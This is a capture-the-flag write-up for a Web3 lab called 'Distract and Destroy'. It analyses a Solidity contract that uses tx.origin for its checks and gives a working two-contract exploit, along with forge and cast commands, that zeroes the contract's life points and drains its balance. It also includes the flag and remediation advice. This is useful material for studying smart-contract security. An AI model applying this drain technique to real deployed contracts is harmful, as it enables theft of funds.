# Distract and Destroy — Web3 Writeup

## Overview

| Item | Value |
| --- | --- |
| Lab type | Web3 / Solidity |
| Endpoint | `<challenge-endpoint>` |
| RPC | `<challenge-rpc-url>` |
| Chain ID | `31337` (`0x7a69`) |
| Setup contract | `<setup-address>` |
| Target contract | `<target-address>` |
| Player address | `<player-address>` |
| Flag | `HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}` |

## Objective

`Setup.isSolved()` is the win condition:

```solidity
function isSolved() public view returns (bool) {
    return address(TARGET).balance == 0;
}
```

The `Creature` target is deployed with **10 wei** of balance and **1000 life points**.
The goal is therefore to make the Creature's balance zero.

## Source review

`Creature.sol`:

```solidity
contract Creature {
    uint256 public lifePoints;
    address public aggro;

    constructor() payable {
        lifePoints = 1000;
    }

    function attack(uint256 _damage) external {
        if (aggro == address(0)) {
            aggro = msg.sender;                    // (1) first caller becomes aggro
        }

        if (_isOffBalance() && aggro != msg.sender) {
            lifePoints -= _damage;                 // (2) only a non-aggro caller deals damage
        } else {
            lifePoints -= 0;
        }
    }

    function loot() external {
        require(lifePoints == 0, "Creature is still alive!");
        payable(msg.sender).transfer(address(this).balance); // (3) drains the contract
    }

    function _isOffBalance() private view returns (bool) {
        return tx.origin != msg.sender;            // (4) EOA vs intermediate contract
    }
}
```

`Setup.sol`:

```solidity
contract Setup {
    Creature public immutable TARGET;

    constructor() payable {
        require(msg.value == 1 ether);
        TARGET = new Creature{value: 10}();
    }

    function isSolved() public view returns (bool) {
        return address(TARGET).balance == 0;
    }
}
```

## Vulnerabilities identified

1. **`tx.origin` used for authorisation logic (`_isOffBalance`).**
   The contract distinguishes a "direct" attacker from an "off-balance" one by comparing
   `tx.origin` (the wallet that started the transaction) with `msg.sender` (the immediate
   caller). This is a classic anti-pattern: it is trivial to make `msg.sender` a helper
   contract so that `tx.origin != msg.sender` is always true. `tx.origin` must never be
   used for authorization.

2. **Broken aggro / damage separation.**
   The first caller is stored as `aggro` and is immune to damage. Because the damage check
   only requires `aggro != msg.sender`, any *second, different* contract can deal arbitrary
   damage. The comparison is against `msg.sender` rather than `tx.origin`, so simply routing
   calls through a second helper contract bypasses it.

3. **No bound on `_damage`.**
   `attack(uint256 _damage)` accepts any amount. A single call with `_damage = 1000`
   reduces `lifePoints` from 1000 to 0, letting the attacker call `loot()` immediately.

4. **`loot()` pays `msg.sender`.**
   Whoever gets `lifePoints` to zero calls `loot()` and receives the Creature's balance.
   With 10 wei in the contract, this satisfies `isSolved()`.

## Exploit design

Two helper contracts are needed because of how `aggro` is compared to `msg.sender`:

1. **`Distractor`** calls `attack(0)`. It is the first caller, so it becomes `aggro`.
   It takes no damage (`aggro == msg.sender`).
2. **`Destroyer`** is a *different* contract. When it calls `attack(1000)`:
   - `tx.origin` is the player EOA,
   - `msg.sender` is `Destroyer`,
   - `aggro` is `Distractor`,
   - so `_isOffBalance() == true` **and** `aggro != msg.sender == true`.
   Result: `lifePoints = 1000 - 1000 = 0`.
3. `Destroyer` calls `loot()` and receives the 10 wei.
4. `Destroyer` forwards the 10 wei to the player.

Using a single contract for both steps would fail: after it calls `attack(0)` it is the
`aggro`, and its later `attack(1000)` hits the `aggro == msg.sender` branch and deals no
damage.

## Exploit contract

`Exploit.sol`:

```solidity
// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Creature} from "./Creature.sol";

contract Distractor {
    function distract(Creature target) external {
        target.attack(0);
    }
}

contract Destroyer {
    address payable private immutable owner;

    constructor(address payable owner_) {
        owner = owner_;
    }

    receive() external payable {}

    function destroy(Creature target) external {
        target.attack(1000);
        target.loot();

        payable(owner).transfer(address(this).balance);
    }
}

contract Exploit {
    constructor(Creature target) {
        Distractor distractor = new Distractor();
        distractor.distract(target);

        Destroyer destroyer = new Destroyer(payable(msg.sender));
        destroyer.destroy(target);
    }
}
```

Notes:

- `Destroyer` needs `receive()` because `loot()` sends it 10 wei.
- `Destroyer`'s `owner` is the player EOA (`msg.sender` of the `Exploit` deployment),
  so the drained balance is forwarded to the player.
- The whole attack happens in the `Exploit` constructor, so one deployment is enough.

## Step-by-step live exploitation

### 1. Confirm connectivity and identify the target

```bash
export RPC=<challenge-rpc-url>
export SETUP=<setup-address>

cast call $SETUP "TARGET()(address)" --rpc-url $RPC
# <target-address>
```

### 2. Check the initial state

```bash
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC               # false
cast call $TARGET "lifePoints()(uint256)" --rpc-url $RPC          # 1000
cast call $TARGET "aggro()(address)" --rpc-url $RPC               # <zero-address>
cast balance $TARGET --rpc-url $RPC                               # 10
```

### 3. Build and deploy the exploit

```bash
export TARGET=<target-address>

forge create src/Exploit.sol:Exploit \
  --rpc-url "$RPC" \
  --private-key "$PRIVATE_KEY" \
  --broadcast \
  --constructor-args "$TARGET"
```

Observed output:

```text
Deployer: <player-address>
Deployed to: <exploit-address>
Transaction hash: <transaction-hash>
```

### 4. Verify the win condition

```bash
cast call $SETUP "isSolved()(bool)" --rpc-url $RPC               # true
cast call $TARGET "lifePoints()(uint256)" --rpc-url $RPC          # 0
cast balance $TARGET --rpc-url $RPC                               # 0
```

### 5. Retrieve the flag

Accessing `/flag` on the challenge web app returns the flag and then resets the chain:

```bash
curl -s <challenge-endpoint>/flag
# HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}
```

## Result

```text
isSolved() : true
lifePoints : 0
balance    : 0 wei
flag       : HTB{tx.0r1gin_c4n_74k3_d0wn_4_m0n5732}
```

## Files

| File | Purpose |
| --- | --- |
| `Creature.sol` | Vulnerable target contract |
| `Setup.sol` | Deployment / win condition |
| `Exploit.sol` | Distractor + Destroyer exploit, executes in constructor |
| `foundry.toml` | Foundry build configuration (solc `0.8.13`) |
| `solve.sh` | End-to-end automated solve script |

## Automated solve

```bash
cd /home/redkite/HTB/blockchain/blockchain_distract_and_destroy
PRIVATE_KEY=<player-private-key> ./solve.sh
```

The script builds the exploit, deploys it against `Setup.TARGET()`, verifies
`isSolved() == true`, and fetches the flag from `/flag`.

## Remediation guidance

- Never use `tx.origin` for authorization. Prefer `msg.sender` and explicit roles/ACLs.
- Do not let `aggro` serve both as a "who hit first" marker and as an immunity check based
  on `msg.sender`; track damage and eligibility with an explicit, auditable state machine.
- Bound `_damage` (e.g. `require(_damage <= maxDamage)`) and validate that the caller is
  allowed to act.
- Remember that `loot()` paying `msg.sender` means anyone who can zero `lifePoints` can
  drain the contract. Treat "who receives funds" as a security-critical decision.
